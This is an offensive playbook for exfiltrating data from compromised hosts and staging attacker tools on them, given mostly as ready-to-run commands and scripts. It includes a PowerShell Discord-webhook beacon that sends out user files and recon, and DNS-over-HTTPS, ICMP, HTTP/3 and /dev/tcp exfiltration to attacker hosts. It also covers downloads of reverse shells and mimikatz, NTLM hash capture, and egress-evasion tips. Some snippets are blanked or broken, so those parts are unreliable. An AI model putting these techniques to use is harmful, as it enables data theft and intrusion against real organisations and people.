# Exfiltration Field Playbook

Operational techniques for moving data off a target host. Each section states when the technique applies, then gives ordered actions and the exact commands.

Reference tables:

| Need | Section |
|---|---|
| Move a file into cloud storage disguised as a backup | Rclone |
| Push to a SaaS app already allowed by egress policy | Webhooks |
| Push to object storage without SDKs on host | Pre-signed / SAS uploads |
| Move data when only UDP/443 is open | HTTP/3 / QUIC |
| Move data when only DNS-shaped traffic is allowed | DoH DNS exfil |
| Move data with no listener on the target | Registry-based return channels |
| Serve files from attacker to target | HTTP download, VBScript, debug.exe, FTP, SMB, SCP, TFTP |
| Serve files from attacker to target over ICMP/SSHFS | ICMP, SSHFS |

## Rclone (cloud/object-storage exfiltration)

**When to use:** You have code execution and want the transfer to look like a routine backup/sync job rather than a bespoke upload tool.

Preconditions: `rclone` binary on target or available to drop; credentials (access key, OAuth token, WebDAV URL) for a remote you control or an existing account.

1. Create the storage backend remote (interactive).
2. Wrap it in a `crypt` remote so filenames and contents are encrypted client-side.
3. Optional: create a `chunker` overlay if the provider caps object size or you want smaller upload units.
4. Upload the staged loot directory.

```
# 1) Create the storage backend remote (interactive)
rclone config # ex: remote

# 2) Wrap it with client-side encryption
rclone config # ex: secret -> remote:path

# 3) Optional: create a chunker overlay for large objects
rclone config # ex: overlay -> secret:

# 4) Upload staged data
rclone copy /loot secret:$(hostname)-$(date +%F) \
--transfers 2 --checkers 2 --bwlimit 4M
# If you created the chunker overlay, upload to overlay:... instead
```

5. Piggyback an approved client instead of a new binary: if the host already syncs OneDrive, Google Drive, or Dropbox, copy loot into the synchronized directory and let the existing client push it.
6. Use a dedicated temporary `rclone.conf` for short-lived ops and delete it after the copy. `crypt` secrets in `rclone.conf` are obscured, not strongly protected at rest. If the config must persist, use `RCLONE_CONFIG_PASS` or `--password-command`.

## Pre-signed / delegated object-storage uploads

**When to use:** You can mint or obtain a short-lived signed URL, or a SAS token. The victim then only needs a stock HTTPS client — no cloud SDK, no long-lived credential.

Preconditions: signed URL scoped to a path, HTTP method, and expiration; Azure `Put Blob` requires the `x-ms-blob-type` header.

1. Linux/macOS — S3 pre-signed PUT:

```
curl -X PUT -T loot.7z \
-H 'Content-Type: application/octet-stream' \
'https://bucket.s3.amazonaws.com/case123/loot.7z? '
```

2. Windows PowerShell — S3 pre-signed PUT:

```
Invoke-WebRequest -Method Put -InFile .\loot.7z `
-ContentType 'application/octet-stream' `
-Uri $presignedUrl
```

3. Azure Blob SAS URL:

```
curl -X PUT --data-binary @loot.7z \
-H 'x-ms-blob-type: BlockBlob' \
-H 'Content-Type: application/octet-stream' \
'https://acct.blob.core.windows.net/container/loot.7z? '
```

4. Verify the object landed by listing with the same credential, not by trusting the PUT return code.

## HTTP/3 (QUIC) upload

**When to use:** Egress inspection is tuned for TLS-over-TCP:443 but UDP/443 is permissive. Requires the attacker endpoint to support native HTTP/3 (reverse proxy or upload endpoint advertising `Alt-Svc: h3`).

1. Learn the server's Alt-Svc advertisement and cache it.
2. Strict mode — fail if QUIC/H3 is unavailable.
3. Opportunistic mode — prefer H3, fall back to h2/h1.
4. Upload with the cached Alt-Svc.

```
# Strict: fail if QUIC/H3 is not available
curl --http3-only -T loot.7z https://attacker-h3.example/upload

# Opportunistic: prefer H3, but fall back to h2/h1 if QUIC fails
curl --http3 -T loot.7z https://attacker-h3.example/upload

# Learn the server's Alt-Svc advertisement and reuse it
curl --alt-svc /tmp/altsvc.cache https://attacker-h3.example/
curl --alt-svc /tmp/altsvc.cache -T loot.7z https://attacker-h3.example/upload
```

## Webhooks (Discord/Slack/Teams) for C2 and data exfiltration

**When to use:** Egress policy allows trusted SaaS collaboration domains and you have no API keys or OAuth flow available. Webhooks are write-only HTTPS endpoints accepting JSON plus optional file parts — low-friction beaconing and exfiltration.

Preconditions: a webhook URL for the target channel; outbound HTTPS to the vendor endpoint.

Endpoint format: Discord uses `https://discord.com/api/webhooks/`. POST `multipart/form-data` with a part named `payload_json` containing `{"content":"…"}` and optional file part(s) named `file`. Slack/Teams use the same shape with different URL and JSON schema.

1. Set the webhook URL and target file.
2. Deploy the beacon/recon/exfil loop.
3. Confirm delivery by HTTP 204 No Content / 200 OK on each POST.

```
# 1) Configure webhook and optional target file
$webhook = "https://discord.com/api/webhooks/YOUR_WEBHOOK_HERE"
$target = Join-Path $env:USERPROFILE "Documents\SENSITIVE_FILE.bin"

# 2) Reuse a single HttpClient
$client = [System.Net.Http.HttpClient]::new()

function Send-DiscordText {
param([string]$Text)
$payload = @{ content = $Text } | ConvertTo-Json -Compress
$jsonContent = New-Object System.Net.Http.StringContent($payload, [System.Text.Encoding]::UTF8, "application/json")
$mp = New-Object System.Net.Http.MultipartFormDataContent
$mp.Add($jsonContent, "payload_json")
$resp = $client.PostAsync($webhook, $mp).Result
Write-Host "[Discord] text -> $($resp.StatusCode)"
}

function Send-DiscordFile {
param([string]$Path, [string]$Name)
if (-not (Test-Path $Path)) { return }
$bytes = [System.IO.File]::ReadAllBytes($Path)
$fileContent = New-Object System.Net.Http.ByteArrayContent(,$bytes)
$fileContent.Headers.ContentType = [System.Net.Http.Headers.MediaTypeHeaderValue]::Parse("application/octet-stream")
$json = @{ content = ":package: file exfil: $Name" } | ConvertTo-Json -Compress
$jsonContent = New-Object System.Net.Http.StringContent($json, [System.Text.Encoding]::UTF8, "application/json")
$mp = New-Object System.Net.Http.MultipartFormDataContent
$mp.Add($jsonContent, "payload_json")
$mp.Add($fileContent, "file", $Name)
$resp = $client.PostAsync($webhook, $mp).Result
Write-Host "[Discord] file $Name -> $($resp.StatusCode)"
}

# 3) Beacon/recon/exfil loop
$ctr = 0
while ($true) {
$ctr++
# Beacon
$beacon = "━━━━━━━━━━━━━━━━━━`n:satellite: Beacon`n```User: $env:USERNAME`nHost: $env:COMPUTERNAME```"
Send-DiscordText -Text $beacon

# Every 2nd: quick folder listing
if ($ctr % 2 -eq 0) {
$dirs = @("Documents","Desktop","Downloads","Pictures")
$acc = foreach ($d in $dirs) {
$p = Join-Path $env:USERPROFILE $d
$items = Get-ChildItem -Path $p -ErrorAction SilentlyContinue | Select-Object -First 3 -ExpandProperty Name
if ($items) { "`n$d:`n - " + ($items -join "`n - ") }
}
Send-DiscordText -Text (":file_folder: **User Dirs**`n━━━━━━━━━━━━━━━━━━`n```" + ($acc -join "") + "```")
}

# Every 3rd: targeted exfil
if ($ctr % 3 -eq 0) { Send-DiscordFile -Path $target -Name ([IO.Path]::GetFileName($target)) }

# Every 4th: basic recon
if ($ctr % 4 -eq 0) {
$who = whoami
$ip = ipconfig | Out-String
$tmp = Join-Path $env:TEMP "recon.txt"
"whoami:: $who`r`nIPConfig::`r`n$ip" | Out-File -FilePath $tmp -Encoding utf8
Send-DiscordFile -Path $tmp -Name "recon.txt"
}

Start-Sleep -Seconds 20
}
```

## Registry values as a return channel (package registry)

**When to use:** Code executes inside a build or documentation worker that already authenticates to a package registry. The registry becomes the outbound channel.

Preconditions: valid publishing credential for the registry, outbound registry access, and a registry API that exposes webhook configuration. This is post-execution only — a successful publish or readable artifact must be observed separately.

1. Compress the response with zlib, URL-safe Base64-encode, strip padding.
2. Split into numbered segments of at most 220 characters.
3. Store the segments as the registry's webhook URL configuration using an account key allowed to manage webhooks.
4. Read back the stored URLs with the same account's key.

```
POST /api/v1/web_hooks gem_name= &url=https://example.com/A000/ /
GET /api/v1/web_hooks.json # read stored URLs using the same account's key
```

5. The authorized reader sorts segments by numeric prefix and reassembles the Base32/Base64 stream; an end marker signals completion.
6. Placeholder hosts in the saved value (e.g. `example.com`) are not evidence of a working endpoint — verify delivery independently.

## Windows Registry values for local staging

**When to use:** You have code execution on a Windows host and write permission to an `HKLM` key. File contents are staged in `REG_SZ` values instead of loose files.

Preconditions: administrative write access to `HKLM:\SOFTWARE`.

1. Enumerate candidate files by extension and size.
2. Base64-encode each file.
3. Write each original path + encoded content into a numbered `REG_SZ` value under `HKLM:\SOFTWARE`.
4. Write a count value.
5. Enumerate the created values afterwards — the counter increments before the size check, so it records files considered, not values written.

```
$files = Get-ChildItem ' ' -Recurse -File | Where-Object {
$_.Length -gt 0 -and $_.Length -lt 700KB -and
$_.Extension -match '\.(txt|csv|xls|xlsx|pdf|docx)$'
} | Select-Object -First 40
$n = 0
foreach ($f in $files) {
$n++
$b64 = [Convert]::ToBase64String([IO.File]::ReadAllBytes($f.FullName))
if ($b64.Length -lt 900000) {
New-ItemProperty -Path HKLM:\SOFTWARE -Name ('FIN{0:D3}' -f $n) -Value ($f.FullName + '|' + $b64) -PropertyType String -Force | Out-Null
}
}
New-ItemProperty -Path HKLM:\SOFTWARE -Name FINCOUNT -Value $n -PropertyType String -Force | Out-Null
```

Note: the registry stages data locally; the registry does not move it off-host. Pair with SMB or HTTP upload. The value names are arbitrary.

## Copy&Paste Base64

**When to use:** You need a file to survive copy/paste through a chat, ticket, or text-only channel.

Linux:

```
base64 -w0 #Encode file
base64 -d file #Decode file
```

Windows:

```
certutil -encode payload.dll payload.b64
certutil -decode payload.b64 payload.dll
```

## HTTP download to target

**When to use:** Standard outbound HTTP works and you need to place a tool on the target.

Linux:

```
wget 10.10.14.14:8000/tcp_pty_backconnect.py -O /dev/shm/.rev.py
wget 10.10.14.14:8000/tcp_pty_backconnect.py -P /dev/shm
curl 10.10.14.14:8000/shell.py -o /dev/shm/shell.py
fetch 10.10.14.14:8000/shell.py #FreeBSD
```

Windows:

```
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64
bitsadmin /transfer transfName /priority high http://example.com/examplefile.pdf C:\downloads\examplefile.pdf

#PS
(New-Object Net.WebClient).DownloadFile("http://10.10.14.2:80/taskkill.exe","C:\Windows\Temp\taskkill.exe")
Invoke-WebRequest "http://10.10.14.2:80/taskkill.exe" -OutFile "taskkill.exe"
wget "http://10.10.14.2/nc.bat.exe" -OutFile "C:\ProgramData\unifivideo\taskkill.exe"

Import-Module BitsTransfer
Start-BitsTransfer -Source $url -Destination $output
#OR
Start-BitsTransfer -Source $url -Destination $output -Asynchronous
```

## Upload receiver (HTTP)

**When to use:** You need an inbound endpoint the target can POST to.

| Variant | Behavior |
|---|---|
| `goshs` | Single binary; upload, download, WebDAV, SFTP, SMB, TLS, auth, share links, OOB callbacks |
| SimpleHttpServerWithFileUploads | Accepts multipart file POSTs |
| SimpleHttpServer (GET/POST logging) | Logs method and headers of every request |
| `uploadserver` (Python module) | File upload with optional basic auth |

1. Install and start `uploadserver`.

```
# Listen to files
python3 -m pip install --user uploadserver
python3 -m uploadserver
# With basic auth:
# python3 -m uploadserver --basic-auth hello:world
```

2. Send a file to it.

```
# Send a file
curl -X POST http://HOST/upload -H -F 'files=@file.txt'
# With basic auth:
curl -X POST http://HOST/upload -H -F 'files=@file.txt' -u hello:world
```

3. Or use `goshs` with the mode that matches the job.

```
# Serve current directory on port 8000
goshs

# Serve with HTTPS (self-signed)
goshs -s -ss

# Serve with basic auth
goshs -b user:password

# Upload-only mode
goshs -uo

# Read-only mode
goshs -ro
```

## HTTPS server

**When to use:** Egress policy allows only TLS; a plaintext listener will be dropped.

1. Generate a self-signed certificate.
2. Run the server.

```
# generate server.xml with the following command:
openssl req -new -x509 -keyout server.pem -out server.pem -days 365 -nodes
# run as follows:
# python simple-https-server.py
# then in your browser, visit:
# https://localhost:443
```

```
### PYTHON 2
import BaseHTTPServer, SimpleHTTPServer
import ssl

httpd = BaseHTTPServer.HTTPServer(('0.0.0.0', 443), SimpleHTTPServer.SimpleHTTPRequestHandler)
httpd.socket = ssl.wrap_socket (httpd.socket, certfile='./server.pem', server_side=True)
httpd.serve_forever()
###
```

```
### PYTHON3
from http.server import HTTPServer, BaseHTTPRequestHandler
import ssl

httpd = HTTPServer(('0.0.0.0', 443), BaseHTTPRequestHandler)
httpd.socket = ssl.wrap_socket(httpd.socket, certfile="./server.pem", server_side=True)
httpd.serve_forever()
###
```

```
### USING FLASK
from flask import Flask, redirect, request
from urllib.parse import quote
app = Flask(__name__)
@app.route('/')
def root():
print(request.get_json())
return "OK"
if __name__ == "__main__":
app.run(ssl_context='adhoc', debug=True, host="0.0.0.0", port=8443)
###
```

## DNS over HTTPS (DoH) exfiltration

**When to use:** Classic UDP/53 DNS is blocked or noisy, but outbound HTTPS to a public resolver is broadly allowed. Keep labels well under the 63-byte DNS limit and use a DNS-safe alphabet (Base32).

1. Base32-encode the payload and strip padding.
2. Fold into ≤32-character labels, prefix each with a zero-padded numeric index.
3. Send each label as a TXT query name through DoH.
4. On your authoritative server for the zone, sort queries by numeric prefix and reconstruct the Base32 stream.

```
# Encode -> split into DNS-safe labels -> send via DoH
base32 -w0 /tmp/loot.bin | tr -d '=' | tr 'A-Z' 'a-z' | fold -w32 | \
nl -nrz -w4 -s. | while read chunk; do
curl --http2 -s \
-H 'accept: application/dns-json' \
"https://dns.google/resolve?name=${chunk}.exf.attacker.tld&type=TXT" \
>/dev/null
done
```

For full bidirectional tunnels (iodine, dnscat2), use a dedicated tunneling toolset instead.

## ICMP exfiltration

**When to use:** ICMP Echo is permitted outbound and other egress is filtered. This is a low-bandwidth fallback — 4 bytes per packet at the default setting.

1. On the target, convert the file to hex and emit one ping per 4-byte line (increase toward 16 if the path tolerates it).
2. On your side, sniff ICMP Echo replies and read the trailing 4 bytes of each payload.

```
# To exfiltrate the content of a file via pings you can do:
xxd -p -c 4 /path/file/exfil | while read line; do ping -c 1 -p $line ; done
#This will 4bytes per ping packet (you could probably increase this until 16)
```

```
from scapy.all import *
#This is ippsec receiver created in the HTB machine Mischief
def process_packet(pkt):
if pkt.haslayer(ICMP):
if pkt[ICMP].type == 0:
data = pkt[ICMP].load[-4:] #Read the 4bytes interesting
print(f"{data.decode('utf-8')}", flush=True, end="")

sniff(iface="tun0", prn=process_packet)
```

## Netcat transfer

**When to use:** You want a raw bidirectional stream with no protocol overhead.

1. Listener on the attacker side writing to a file.
2. Sender on the victim side.

```
nc -lvnp 4444 > new_file
nc -vn 4444 file #Inside attacker
cat /path/file > /dev/tcp/10.10.10.10/80 #Inside victim
```

Upload a file to the victim:

```
nc -w5 -lvnp 80 file.txt
```

## FTP

**When to use:** You need an anonymous or credentialed file drop with resumable transfers; FTP traffic is often permitted where it should not be.

1. Pick a server implementation.
2. Configure and start it.
3. Pull or push with the Windows client script.

Python server:

```
pip3 install pyftpdlib
python3 -m pyftpdlib -p 21
```

NodeJS server:

```
sudo npm install -g ftp-srv --save
ftp-srv ftp://0.0.0.0:9876 --root /tmp
```

pure-ftp server:

```
apt-get update && apt-get install pure-ftp
```

```
#Run the following script to configure the FTP server
#!/bin/bash
groupadd ftpgroup
useradd -g ftpgroup -d /dev/null -s /etc ftpuser
pure-pwd useradd fusr -u ftpuser -d /ftphome
pure-pw mkdb
cd /etc/pure-ftpd/auth/
ln -s ../conf/PureDB 60pdb
mkdir -p /ftphome
chown -R ftpuser:ftpgroup /ftphome/
/etc/init.d/pure-ftpd restart
```

Windows client (use `fusr:ftp` for pure-ftp):

```
#Work well with python. With pure-ftp use fusr:ftp
echo open 10.11.0.41 21 > ftp.txt
echo USER anonymous >> ftp.txt
echo anonymous >> ftp.txt
echo bin >> ftp.txt
echo GET mimikatz.exe >> ftp.txt
echo bye >> ftp.txt
ftp -n -v -s:ftp.txt
```

## SMB

**When to use:** Windows targets routinely allow SMB; you can also harvest NTLM hashes from connecting clients.

1. Start the server (Impacket) sharing the current directory or a specific folder.
2. Or install Samba and add the share block.
3. Connect from Windows with `net use` or a PSDrive.

```
kali_op1> impacket-smbserver -smb2support kali `pwd` # Share current directory
kali_op2> smbserver.py -smb2support name /path/folder # Share a folder
#For new Win10 versions
impacket-smbserver -smb2support -user test -password test test `pwd`
```

```
apt-get install samba
mkdir /tmp/smb
chmod 777 /tmp/smb
#Add to the end of /etc/samba/smb.conf this:
[public]
comment = Samba on Ubuntu
path = /tmp/smb
read only = no
browsable = yes
guest ok = Yes
#Start samba
service smbd restart
```

```
CMD-Wind> \\10.10.14.14\path\to\exe
CMD-Wind> net use z: \\10.10.14.14\test /user:test test #For SMB using credentials

WindPS-1> New-PSDrive -Name "new_disk" -PSProvider "FileSystem" -Root "\\10.10.14.9\kali"
WindPS-2> cd new_disk:
```

NTLM capture with `goshs`:

```
# Start SMB server with NTLM hash capture
goshs -smb -smb-domain CORP
```

## SCP

**When to use:** The target already runs sshd and you have a credential or key.

1. Copy from the target to your host.

```
scp @ : /
```

## SSHFS

**When to use:** The victim exposes SSH; mount its filesystem locally to browse and pull without repeated scp calls.

1. Install sshfs, create a mount point, mount the remote path.

```
sudo apt-get install sshfs
sudo mkdir /mnt/sshfs
sudo sshfs -o allow_other,default_permissions @ : / /mnt/sshfs/
```

## TFTP

**When to use:** UDP/69 is permitted and you need a trivial no-auth file transfer.

Preconditions: TFTP must be explicitly installed on modern Windows (built in on XP and 2003). UDP/69 may be filtered.

1. Start a TFTP server on the attacker side and copy the payload into its root.
2. Fetch it from the target.

```
#I didn't get this options working and I prefer the python option
mkdir /tftp
atftpd --daemon --port 69 /tftp
cp /path/tp/nc.exe /tftp
```

```
pip install ptftpd
ptftpd -p 69 tap0 . # ptftp -p
```

```
tftp -i get nc.exe
```

## SMTP receiver

**When to use:** You need to catch email callbacks or deliver outbound data through a mail path.

1. Start a debugging SMTP server on port 25.
2. Or use `goshs` for a combined DNS/SMTP OOB setup.

```
sudo python -m smtpd -n -c DebuggingServer :25
```

```
# Start SMTP callback server
goshs -smtp -smtp-domain [REDACTED]
```

```
# DNS + SMTP combined
goshs -dns -dns-ip 10.10.10.10 -smtp -smtp-domain [REDACTED]
```

## OOB callbacks via DNS and SMTP with goshs

**When to use:** The target has no inbound path; you need the target to call home. `goshs` provides DNS, SMTP, and NTLM hash capture callbacks in one binary.

```
# DNS callback server
goshs -dns -dns-ip 10.10.10.10
```

```
# Tunnel via localhost.run (no port forwarding needed)
goshs -tunnel
```

## VBScript downloader

**When to use:** Windows host blocks PowerShell or modern downloaders but allows `cscript` with WinHTTP.

1. Serve the payload over HTTP from your host.
2. Write the script on the target.
3. Execute it with the URL and destination path.

```
Attacker> python -m SimpleHTTPServer 80
```

```
echo strUrl = WScript.Arguments.Item(0) > wget.vbs
echo StrFile = WScript.Arguments.Item(1) >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DEFAULT = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PRECONFIG = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DIRECT = 1 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PROXY = 2 >> wget.vbs
echo Dim http, varByteArray, strData, strBuffer, lngCounter, fs, ts >> wget.vbs
echo Err.Clear >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set http = CreateObject("WinHttp.WinHttpRequest.5.1") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("WinHttp.WinHttpRequest") >> wget.vbs
echo If http Is Nothing Then Set http =CreateObject("MSXML2.ServerXMLHTTP") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("Microsoft.XMLHTTP") >> wget.vbs
echo http.Open "GET", strURL, False >> wget.vbs
echo http.Send >> wget.vbs
echo varByteArray = http.ResponseBody >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set fs = CreateObject("Scripting.FileSystemObject") >> wget.vbs
echo Set ts = fs.CreateTextFile(StrFile, True) >> wget.vbs
echo strData = "" >> wget.vbs
echo strBuffer = "" >> wget.vbs
echo For lngCounter = 0 to UBound(varByteArray) >> wget.vbs
echo ts.Write Chr(255 And Ascb(Midb(varByteArray,lngCounter + 1, 1))) >> wget.vbs
echo Next >> wget.vbs
echo ts.Close >> wget.vbs
```

```
cscript wget.vbs http://10.11.0.5/evil.exe evil.exe
```

## debug.exe hex reassembly

**When to use:** The target blocks file downloads but permits pasting text into a shell, and `debug.exe` is present (older Windows installs).

Preconditions: `debug.exe` present; hard limit of 64 KB for the reassembled file — compress the payload first.

1. Compress the binary to fit under the limit.
2. Convert to a bat/hex listing.
3. Paste the text into the Windows shell; the file is recreated.

```
# Reduce the size
upx -9 nc.exe
wine exe2bat.exe nc.exe nc.txt
```

## PHP one-liner download

**When to use:** The target hosts PHP and you can write a file into a web-served directory.

1. Create the dropper file in the web root.

```
echo " " > down2.php
```

## Commonly whitelisted domains for exfiltration

**When to use:** You need an egress destination that corporate policy already trusts, and the exact policy content is unknown.

1. Query the aggregated list of commonly whitelisted domains.
2. Pick a domain whose subdomain space you can obtain or where a hosted service can accept your POST/PUT.
3. Confirm the target's proxy actually permits it before staging data.

```
https://lots-project.com/
```
